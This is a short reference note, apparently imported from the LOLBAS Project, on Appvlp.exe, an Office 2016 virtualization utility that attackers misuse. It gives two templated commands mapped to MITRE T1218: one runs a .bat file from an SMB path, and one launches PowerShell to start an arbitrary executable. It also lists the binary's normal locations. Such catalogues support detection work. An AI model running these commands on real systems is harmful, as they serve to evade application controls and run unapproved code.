---
title: "Appvlp.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, execute]
---
# Appvlp.exe

Application Virtualization Utility Included with Microsoft Office 2016

## How attackers use it
- **Execute** (T1218): Executes .bat file through AppVLP.exe
  `AppVLP.exe {PATH_SMB:.bat}`
- **Execute** (T1218): Executes powershell.exe as a subprocess of AppVLP.exe and run the respective PS command.
  `AppVLP.exe powershell.exe -c "$e=New-Object -ComObject shell.application;$e.ShellExecute('{PATH:.exe}','', '', 'open', 1)"`

## Normal locations
- `C:\Program Files\Microsoft Office\root\client\appvlp.exe`
- `C:\Program Files (x86)\Microsoft Office\root\client\appvlp.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
